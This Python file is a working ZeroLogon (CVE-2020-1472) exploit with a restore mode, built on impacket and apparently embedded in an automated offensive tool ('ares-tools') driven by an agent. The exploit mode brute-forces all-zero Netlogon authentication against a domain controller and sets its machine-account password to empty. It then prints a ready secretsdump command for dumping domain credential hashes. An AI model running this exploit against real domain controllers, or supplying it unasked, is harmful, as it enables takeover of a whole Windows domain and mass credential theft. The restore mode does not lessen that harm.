#!/usr/bin/env python3
"""ZeroLogon (CVE-2020-1472) exploit/restore primitive.

Embedded by ares-tools/src/privesc/zerologon.rs and spawned as
``python3 <tmp>/ares_zerologon_<nanos>.py``. Adapted from Tom Tervoort /
Secura's CVE-2020-1472 whitepaper PoC and dirkjanm's CVE-2020-1472
(cve-2020-1472-exploit.py + restorepassword.py), both public.

This is a *primitive*, not a chain: it only speaks MS-NRPC. Running the
follow-up DCSync (impacket-secretsdump with the empty machine-account hash)
and deciding to restore stay with the agent.

Modes:
  exploit  --dc-ip IP --dc-host NAME --domain REALM [--max-attempts N]
      Authenticate with an all-zero client credential (1/256 rounds succeed
      on a vulnerable DC) and send NetrServerPasswordSet2 to set the machine
      account password to EMPTY. On success prints a ZEROLOGON_RESET_OK line
      that the parser arm records into operation state, so the follow-up
      no-auth secretsdump dispatch resolves a principal hash.
  restore  --dc-ip IP --dc-host NAME --domain REALM --original-ntlm-hash H
      Re-authenticate with an empty shared secret (the current, reset state)
      and write the original NT hash back. The ClearNewPassword blob carries
      a 16-byte OWF directly, so the hash from the secretsdump $MACHINE.ACC
      row is enough - no plaintext needed.
"""

import argparse
import struct
import sys
from binascii import unhexlify

from impacket.dcerpc.v5 import epm, nrpc, transport

EMPTY_NTLM_HASH = "31d6cfe0d16ae931b73c59d7e0c089c0"
NEGOTIATE_FLAGS = 0x212FFFFF  # standard client flags incl. AES, sign/seal off
CLIENT_CHALLENGE = b"12345678"
MAX_ATTEMPTS = 2000  # expected average for a vulnerable DC: 256


def fail(msg):
    print(f"[!] {msg}", file=sys.stderr)
    sys.exit(1)


def connect(dc_ip):
    """Bind to the DC's Netlogon service over ncacn_ip_tcp (via epmapper)."""
    try:
        binding = epm.hept_map(dc_ip, nrpc.MSRPC_UUID_NRPC, protocol="ncacn_ip_tcp")
    except Exception as ex:
        fail(f"endpoint mapper lookup against {dc_ip} failed (port 135 closed?): {ex}")
    rpc_con = transport.DCERPCTransportFactory(binding).get_dce_rpc()
    rpc_con.connect()
    rpc_con.bind(nrpc.MSRPC_UUID_NRPC)
    return rpc_con


def try_zero_credential_auth(rpc_con, dc_handle, computer):
    """One all-zero-challenge / all-zero-credential authenticate round.

    Returns True when the DC accepted the zero credential (vulnerable),
    False when it answered STATUS_ACCESS_DENIED (patched or wrong account).
    """
    plaintext = b"\x00" * 8
    ciphertext = b"\x00" * 8
    nrpc.hNetrServerReqChallenge(
        rpc_con, dc_handle + "\x00", computer + "\x00", plaintext
    )
    try:
        server_auth = nrpc.hNetrServerAuthenticate3(
            rpc_con,
            dc_handle + "\x00",
            computer + "$\x00",
            nrpc.NETLOGON_SECURE_CHANNEL_TYPE.ServerSecureChannel,
            computer + "\x00",
            ciphertext,
            NEGOTIATE_FLAGS,
        )
    except nrpc.DCERPCSessionError as ex:
        if ex.get_error_code() == 0xC0000022:
            return False
        raise
    return server_auth["ErrorCode"] == 0


def cmd_exploit(args):
    computer = args.dc_host.rstrip("$")
    dc_handle = "\\\\" + computer
    rpc_con = connect(args.dc_ip)
    print(
        f"[*] ZeroLogon (CVE-2020-1472): probing {dc_handle} ({args.dc_ip}), "
        f"machine account {computer}$"
    )
    for attempt in range(1, args.max_attempts + 1):
        if not try_zero_credential_auth(rpc_con, dc_handle, computer):
            if attempt % 32 == 0:
                print(f"[*] attempt {attempt}: no zero-credential auth yet", flush=True)
            continue
        # Zero-credential auth accepted - send the password reset.
        request = nrpc.NetrServerPasswordSet2()
        request["PrimaryName"] = dc_handle + "\x00"
        request["AccountName"] = computer + "$\x00"
        request["SecureChannelType"] = nrpc.NETLOGON_SECURE_CHANNEL_TYPE.ServerSecureChannel
        authenticator = nrpc.NETLOGON_AUTHENTICATOR()
        authenticator["Credential"] = b"\x00" * 8
        authenticator["Timestamp"] = 0
        request["Authenticator"] = authenticator
        request["ComputerName"] = computer + "\x00"
        request["ClearNewPassword"] = b"\x00" * 516
        try:
            resp = rpc_con.request(request)
        except nrpc.DCERPCSessionError as ex:
            if ex.get_error_code() == 0xC0000022:
                continue  # this round's session was rejected; authenticate again
            raise
        if resp["ErrorCode"] != 0:
            continue
        print(f"[+] ZEROLOGON_RESET_OK username={computer}$ domain={args.domain} ntlm={EMPTY_NTLM_HASH}")
        print(f"[+] Machine account password for {computer}$ is now EMPTY on {args.dc_ip}.")
        print(
            "[*] NEXT: secretsdump 'DOMAIN/"
            f"{computer}$@{args.dc_ip}' -hashes aad3b435b51404eeaad3b435b51404ee:{EMPTY_NTLM_HASH}"
        )
        print(
            "[*] Run it once WITHOUT -just-dc as well: the $MACHINE.ACC row of that "
            "dump holds the original NT hash that zerologon_restore needs."
        )
        return 0
    fail(
        "target never accepted zero-credential Netlogon auth - patched, hardened, "
        "or wrong dc_host. zerologon_check (netexec) is the read-only probe."
    )


def cmd_restore(args):
    computer = args.dc_host.rstrip("$")
    dc_handle = "\\\\" + computer
    ntlm = args.original_ntlm_hash.strip().lower()
    if ntlm.startswith(":"):
        ntlm = ntlm.split(":")[-1]
    if len(ntlm) != 32 or any(c not in "0123456789abcdef" for c in ntlm):
        fail(f"malformed NTLM hash argument ({len(ntlm)} chars) - expected 32 hex chars")
    original = unhexlify(ntlm)

    rpc_con = connect(args.dc_ip)
    resp = nrpc.hNetrServerReqChallenge(
        rpc_con, dc_handle + "\x00", computer + "\x00", CLIENT_CHALLENGE
    )
    server_challenge = resp["ServerChallenge"]
    # Session key from the CURRENT password, which is empty after zerologon_exploit.
    session_key = nrpc.ComputeSessionKeyAES("", CLIENT_CHALLENGE, server_challenge)
    ppp = nrpc.ComputeNetlogonCredentialAES(CLIENT_CHALLENGE, session_key)
    try:
        nrpc.hNetrServerAuthenticate3(
            rpc_con,
            dc_handle + "\x00",
            computer + "$\x00",
            nrpc.NETLOGON_SECURE_CHANNEL_TYPE.ServerSecureChannel,
            computer + "\x00",
            ppp,
            NEGOTIATE_FLAGS,
        )
    except nrpc.DCERPCSessionError as ex:
        fail(
            "zero-credential Netlogon auth refused "
            f"(0x{ex.get_error_code():08x}) - the machine account password is not empty. "
            "zerologon_restore must run after zerologon_exploit."
        )
    client_stored_credential = struct.pack("<Q", struct.unpack("<Q", ppp)[0] + 10)

    request = nrpc.NetrServerPasswordSet2()
    request["PrimaryName"] = dc_handle + "\x00"
    request["AccountName"] = computer + "$\x00"
    request["SecureChannelType"] = nrpc.NETLOGON_SECURE_CHANNEL_TYPE.ServerSecureChannel
    authenticator = nrpc.NETLOGON_AUTHENTICATOR()
    authenticator["Credential"] = nrpc.ComputeNetlogonCredentialAES(
        client_stored_credential, session_key
    )
    authenticator["Timestamp"] = 10
    request["Authenticator"] = authenticator
    request["ComputerName"] = computer + "\x00"
    # A 16-byte ClearNewPassword payload is taken as the raw OWF, so the
    # original hash restores the password without knowing the plaintext.
    indata = b"\x00" * (512 - len(original)) + original + struct.pack("<L", len(original))
    request["ClearNewPassword"] = nrpc.ComputeNetlogonCredentialAES(indata, session_key)
    resp = rpc_con.request(request)
    if resp["ErrorCode"] != 0:
        fail(f"NetrServerPasswordSet2 returned ErrorCode {resp['ErrorCode']}")
    print(f"[+] ZEROLOGON_RESTORE_OK username={computer}$ domain={args.domain}")
    print(f"[+] Original password hash restored for {computer}$ on {args.dc_ip}.")
    return 0


def main():
    parser = argparse.ArgumentParser(description="ZeroLogon CVE-2020-1472 primitive")
    parser.add_argument("--mode", choices=["exploit", "restore"], required=True)
    parser.add_argument("--dc-ip", required=True)
    parser.add_argument("--dc-host", required=True, help="DC NetBIOS computer name")
    parser.add_argument("--domain", default="")
    parser.add_argument("--max-attempts", type=int, default=MAX_ATTEMPTS)
    parser.add_argument("--original-ntlm-hash", default="")
    args = parser.parse_args()
    if args.mode == "exploit":
        sys.exit(cmd_exploit(args))
    sys.exit(cmd_restore(args))


if __name__ == "__main__":
    main()
